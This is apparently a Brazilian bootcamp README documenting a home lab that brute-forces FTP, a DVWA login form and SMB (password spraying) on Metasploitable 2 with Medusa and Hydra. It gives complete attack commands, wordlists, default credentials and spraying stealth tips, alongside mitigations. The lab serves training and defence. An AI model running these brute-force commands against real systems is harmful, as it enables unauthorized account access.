# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

> Projeto prático do Bootcamp **Santander – Cibersegurança do Zero à Prática** (DIO).
> Documentação de um laboratório de auditoria de senhas em **ambiente controlado e isolado**, cobrindo ataques de força bruta em **FTP**, **formulário web (DVWA)** e **SMB (password spraying)**, com as respectivas **medidas de mitigação**.

---

## Aviso Legal e Ético

Todo o conteúdo deste repositório foi executado em um **laboratório pessoal, isolado e de uso exclusivamente educacional**, composto por máquinas virtuais que eu mesma configurei em uma rede *host-only* (sem acesso à internet ou a redes de terceiros).

Os alvos utilizados — **Metasploitable 2** e **DVWA (Damn Vulnerable Web Application)** — são sistemas **projetados propositalmente para serem vulneráveis** e destinados ao treinamento de segurança.

Ataques de força bruta contra sistemas, redes, contas ou serviços **sem autorização explícita e por escrito do proprietário são crime** (no Brasil, enquadrados na Lei nº 12.737/2012 – "Lei Carolina Dieckmann" – e na LGPD, entre outros). O objetivo aqui é **aprender a identificar e corrigir** essas fraquezas — ou seja, defender.

---

## Índice

1. [Objetivos de Aprendizagem](#objetivos-de-aprendizagem)
2. [Conceitos: o que é Força Bruta](#conceitos-o-que-é-força-bruta)
3. [Arquitetura do Laboratório](#arquitetura-do-laboratório)
4. [Reconhecimento (Recon)](#reconhecimento-recon)
5. [Criação das Wordlists](#criação-das-wordlists)
6. [Cenário 1 – Força Bruta em FTP](#cenário-1--força-bruta-em-ftp)
7. [Cenário 2 – Força Bruta em Formulário Web (DVWA)](#cenário-2--força-bruta-em-formulário-web-dvwa)
8. [Cenário 3 – Password Spraying em SMB](#cenário-3--password-spraying-em-smb)
9. [Limitações do Medusa](#limitações-do-medusa)
10. [Medidas de Mitigação e Prevenção](#medidas-de-mitigação-e-prevenção)
11. [Scripts de apoio](#scripts-de-apoio)
12. [Conclusão e Aprendizados](#conclusão-e-aprendizados)
13. [Referências](#referências)

---

## Objetivos de Aprendizagem

Ao final deste laboratório, os seguintes objetivos foram exercitados:

- Compreender ataques de força bruta em diferentes serviços (**FTP, Web e SMB**);
- Utilizar o **Kali Linux** e o **Medusa** para auditoria de segurança em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e **propor medidas de mitigação**;
- Utilizar o **GitHub** como portfólio técnico.

---

## Conceitos: o que é Força Bruta

Um **ataque de força bruta** tenta descobrir uma credencial testando, de forma automatizada, muitas combinações de usuário e senha até encontrar uma válida. Variações importantes:

| Técnica | Descrição | Por que funciona |
|---|---|---|
| **Brute force puro (permutação)** | Testa todas as combinações possíveis de caracteres | Senhas curtas/simples |
| **Ataque de dicionário** | Testa senhas de uma lista pré-definida (wordlist) | Reuso de senhas comuns |
| **Ataque híbrido** | Dicionário + variações (senha base + números, trocas de caracteres via *mangling rules*) | Senhas "base" com pequenas variações |
| **Password spraying** | Testa **uma** senha comum contra **muitos** usuários | Evita bloqueio de conta por tentativas |
| **Credential stuffing** | Usa pares usuário/senha vazados em outros serviços | Reuso de credenciais entre sistemas |

O **password spraying** é especialmente relevante em ambientes corporativos: ao inverter a lógica (uma senha → muitos usuários), o atacante evita acionar políticas de *lockout* que bloqueiam a conta após N tentativas.

---

## Arquitetura do Laboratório

Duas máquinas virtuais no **VirtualBox**, conectadas por uma **rede interna / host-only** (isolada da internet):

```
┌─────────────────────────────┐        Rede host-only        ┌─────────────────────────────┐
│      ATACANTE (auditor)     │       192.168.56.0/24        │        ALVO (vulnerável)    │
│                             │ ───────────────────────────► │                             │
│   Kali Linux                │                              │   Metasploitable 2 + DVWA   │
│   IP: 192.168.56.101        │                              │   IP: 192.168.56.102        │
│   Ferramentas: Medusa,      │                              │   Serviços: FTP (21),       │
│   Nmap, smbclient,          │                              │   HTTP/DVWA (80),           │
│   enum4linux, crunch        │                              │   SMB (139/445)             │
└─────────────────────────────┘                              └─────────────────────────────┘
```

> Os IPs acima são exemplos. Confirme os seus com `ip a` (Kali) e no login do Metasploitable. A rede **host-only** garante que o tráfego de ataque jamais saia do seu computador.

**Credenciais padrão do Metasploitable 2:** usuário `msfadmin` / senha `msfadmin`.

### Configuração resumida
1. Importar as duas VMs no VirtualBox.
2. Em cada VM: *Configurações → Rede → Adaptador 1 → "Rede somente de hospedeiro" (host-only)*.
3. Subir as duas e anotar os IPs.
4. Validar conectividade a partir do Kali: `ping -c 3 192.168.56.102`.

---

## Reconhecimento (Recon)

Antes de qualquer tentativa de acesso, mapear os serviços expostos com o **Nmap**:

```bash
# Descoberta de versões e serviços abertos no alvo
nmap -sV -p- 192.168.56.102 -oN images/nmap_alvo.txt
```

Saída esperada (resumida) no Metasploitable 2:

```
21/tcp    open  ftp         vsftpd 2.3.4
22/tcp    open  ssh         OpenSSH 4.7p1
80/tcp    open  http        Apache httpd 2.2.8
139/tcp   open  netbios-ssn Samba smbd 3.X
445/tcp   open  netbios-ssn Samba smbd 3.X
3306/tcp  open  mysql       MySQL 5.0.51a
```

Isso confirma os três serviços que serão auditados: **FTP (21)**, **HTTP/DVWA (80)** e **SMB (139/445)**.

---

## Criação das Wordlists

A qualidade do ataque depende da qualidade das listas. Para o laboratório, criei listas pequenas e direcionadas (incluídas na pasta [`/wordlists`](./wordlists)).

### Lista de usuários (`wordlists/usuarios.txt`)
```
msfadmin
admin
user
root
service
postgres
```

### Lista de senhas (`wordlists/senhas.txt`)
```
msfadmin
123456
password
admin
root
senha123
Password1
qwerty
```

### Gerando wordlists com ferramentas do Kali

```bash
# crunch: todas as combinações de 4 dígitos numéricos
crunch 4 4 0123456789 -o wordlists/pin4.txt

# rockyou (wordlist clássica já incluída no Kali)
ls -lh /usr/share/wordlists/rockyou.txt.gz
gunzip -k /usr/share/wordlists/rockyou.txt.gz   # descompacta mantendo o .gz

# cewl: gera wordlist a partir das palavras de um site/alvo web
cewl http://192.168.56.102/ -w wordlists/cewl_alvo.txt

# junção de listas: combinar várias wordlists em uma só (sem duplicatas)
cat wordlists/senhas.txt wordlists/cewl_alvo.txt | sort -u > wordlists/combinada.txt

# mangling rules: gerar variações de um dicionário (senha -> Senha, senha123, s3nha...)
john --wordlist=wordlists/senhas.txt --rules --stdout > wordlists/senhas_variacoes.txt
```

As *mangling rules* (ataque híbrido) aplicam transformações automáticas a cada palavra da lista — adicionar números/símbolos, alternar maiúsculas, trocar letras por números (*leet*) — cobrindo as senhas "quase fortes" que usuários costumam criar.

> Em um ataque real contra senha forte, `rockyou.txt` (14+ milhões de senhas) é o ponto de partida. No laboratório, listas curtas bastam para demonstrar o conceito rapidamente.

---

## Cenário 1 – Força Bruta em FTP

O serviço **vsftpd** na porta 21 aceita autenticação por usuário/senha — alvo clássico de força bruta.

### Sintaxe do Medusa
```
medusa -h <alvo> -U <lista_usuarios> -P <lista_senhas> -M <módulo> [opções]
```
| Flag | Significado |
|---|---|
| `-h` | Host alvo (`-H` para arquivo com vários hosts) |
| `-u` / `-U` | Um usuário / arquivo de usuários |
| `-p` / `-P` | Uma senha / arquivo de senhas |
| `-M` | Módulo do serviço (`ftp`, `ssh`, `smbnt`, `web-form`, ...) |
| `-t` | Threads/conexões paralelas |
| `-f` | Para no primeiro login válido encontrado (por host) |
| `-O` | Arquivo de log da saída |

### Ataque
```bash
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp -t 4 -f -O images/ftp_resultado.log
```

### Resultado esperado
```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação do acesso
```bash
ftp 192.168.56.102
# Name: msfadmin   Password: msfadmin
ftp> ls
ftp> bye
```

---

## Cenário 2 – Força Bruta em Formulário Web (DVWA)

O **DVWA** possui um módulo *Brute Force* próprio em `vulnerabilities/brute/`. Aqui o desafio é diferente do FTP: a aplicação responde sempre com HTTP 200, e o sucesso/falha é indicado por **uma string na página** (ex.: "Username and/or password incorrect.").

### Preparação
1. No DVWA, logar com `admin` / `password`.
2. Definir *DVWA Security* como **Low** (menu *DVWA Security*).
3. Mapear os parâmetros do formulário (via DevTools/Burp): `username`, `password`, e a *signal string* de falha.

### Ataque com o módulo `web-form` do Medusa
```bash
medusa -h 192.168.56.102 -u admin -P wordlists/senhas.txt -M web-form -m \
  FORM:"/dvwa/vulnerabilities/brute/" -m \
  FORM-DATA:"get?username=&password=&Login=Login" -m \
  DENY-SIGNAL:"incorrect"
```

- `DENY-SIGNAL` = texto que aparece **quando falha**; se ele **não** aparecer, o Medusa marca como sucesso.

### Observação honesta (ver *Limitações*)
No **nível Low** o ataque funciona bem. A partir do nível **Medium/High**, o DVWA passa a exigir um **token anti-CSRF (`user_token`)** que muda a cada requisição — e o módulo `web-form` do Medusa **não lida bem com tokens dinâmicos**. Nesse caso, a abordagem robusta é o **Hydra** com o módulo `http-get-form` capturando o token, ou o **Patator**:

```bash
hydra -l admin -P wordlists/senhas.txt 192.168.56.102 \
  http-get-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:incorrect:H=Cookie: PHPSESSID=<sua_sessao>; security=low"
```

---

## Cenário 3 – Password Spraying em SMB

Simula um **cenário corporativo mal configurado**: vários usuários, uma senha fraca e comum. A estratégia é **password spraying** (uma senha → muitos usuários), que evita o bloqueio de contas.

### Passo 1 – Enumeração de usuários SMB
```bash
# enum4linux: enumera usuários, grupos e compartilhamentos
enum4linux -U 192.168.56.102

# Alternativa com Nmap
nmap --script smb-enum-users -p 445 192.168.56.102
```
Com os usuários descobertos, montar `wordlists/usuarios_smb.txt`.

### Passo 2 – Spraying com Medusa (módulo `smbnt`)
```bash
# UMA senha (-p) contra VÁRIOS usuários (-U)
medusa -h 192.168.56.102 \
       -U wordlists/usuarios_smb.txt \
       -p 'senha123' \
       -M smbnt -t 1 -O images/smb_spray.log
```
> `-t 1` (baixa paralelização) torna o spraying mais "discreto" e realista.

### Passo 3 – Validação com smbclient
```bash
# Listar compartilhamentos com a credencial encontrada
smbclient -L //192.168.56.102/ -U msfadmin%msfadmin

# Acessar um compartilhamento
smbclient //192.168.56.102/tmp -U msfadmin%msfadmin
smb: \> ls
smb: \> exit
```

---

## Limitações do Medusa

Pontos observados durante o laboratório (reforçados na aula extra):

- **Formulários com token anti-CSRF / sessão dinâmica:** o módulo `web-form` não acompanha tokens que mudam a cada requisição → preferir Hydra/Patator.
- **Dependência da *signal string*:** se a string de falha for mal definida, há falsos positivos/negativos.
- **CAPTCHA e rate limiting:** qualquer proteção que atrase ou bloqueie tentativas inviabiliza o ataque automatizado (que é exatamente o objetivo defensivo!).
- **Ruído na rede:** muitas conexões paralelas (`-t` alto) são facilmente detectadas por IDS/IPS e logs.
- **Serviços modernos (MFA, OAuth):** força bruta de senha isolada não vence um segundo fator.

Cada limitação do atacante é, na prática, **uma recomendação de defesa**.

---

## Medidas de Mitigação e Prevenção

| Vetor | Mitigação recomendada |
|---|---|
| **Geral** | Política de senhas fortes (tamanho + complexidade), proibição de senhas vazadas, **MFA/2FA** |
| **Bloqueio** | *Account lockout* após N tentativas + **rate limiting** por IP/usuário |
| **FTP** | Desativar FTP anônimo, migrar para **SFTP/FTPS**, restringir por IP, monitorar logs de autenticação |
| **Web (DVWA)** | **Token anti-CSRF**, CAPTCHA após falhas, atraso progressivo (*throttling*), WAF, logs de tentativas |
| **SMB** | Desativar **SMBv1**, exigir **SMB signing**, senhas fortes, segmentação de rede, desativar compartilhamentos desnecessários |
| **Monitoramento** | **fail2ban**, SIEM/IDS (alertas de múltiplas falhas), bloqueio automático de IPs suspeitos |
| **Superfície** | Desligar serviços não utilizados, manter sistemas atualizados, **least privilege** nas contas |

### Exemplo prático: fail2ban contra força bruta em SSH/FTP
```bash
sudo apt install fail2ban
# /etc/fail2ban/jail.local
[sshd]
enabled  = true
maxretry = 3
bantime  = 1h
findtime = 10m
```
Após 3 falhas em 10 minutos, o IP é banido por 1 hora — neutralizando o ataque automatizado.

---

## Scripts de apoio

Além da documentação, o repositório inclui utilitários na pasta [`/scripts`](./scripts). Todos têm uso estritamente educacional e um cabeçalho explicando o escopo.

| Script | Função |
|---|---|
| `recon.sh` | Reconhecimento do alvo (nmap + enum4linux) no laboratório |
| `gerar_relatorio.sh` | Lê as saídas de nmap/Medusa e gera um relatório Markdown consolidado |
| `hardening.sh` | Aplica medidas de defesa (fail2ban, recomendações SMB/FTP) em um host de teste |
| `auditar_senhas.py` | Auditor defensivo que aponta senhas fracas e reforça a política de senhas |

---

## Conclusão e Aprendizados

Este laboratório demonstrou, de ponta a ponta, como um ataque de força bruta é conduzido contra três serviços distintos (FTP, Web e SMB) em um ambiente **controlado e autorizado**, e — mais importante — **como cada ataque é neutralizado por boas práticas de segurança**.

Principais aprendizados:
- A maior vulnerabilidade quase nunca é técnica: é a **senha fraca e reutilizada**.
- **Password spraying** mostra por que *lockout* sozinho não basta — é preciso monitoramento.
- As **limitações das ferramentas de ataque** (token CSRF, CAPTCHA, MFA, fail2ban) são o mapa das **defesas** que devemos implementar.
- Documentar o processo é tão importante quanto executá-lo: evidências claras tornam o trabalho auditável e reproduzível.

> Pensar como atacante para **defender melhor** — essa é a essência do pentest ético.

---

## Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [Medusa – Documentação](http://foofus.net/goons/jmk/medusa/medusa.html)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 – Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)
- [OWASP – Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)
- Lei nº 12.737/2012 (Invasão de dispositivo informático) e LGPD (Lei nº 13.709/2018)

---

> Projeto desenvolvido por **Isabelli Reno** para o Bootcamp *Santander – Cibersegurança do Zero à Prática* (DIO). Uso estritamente educacional em ambiente isolado.
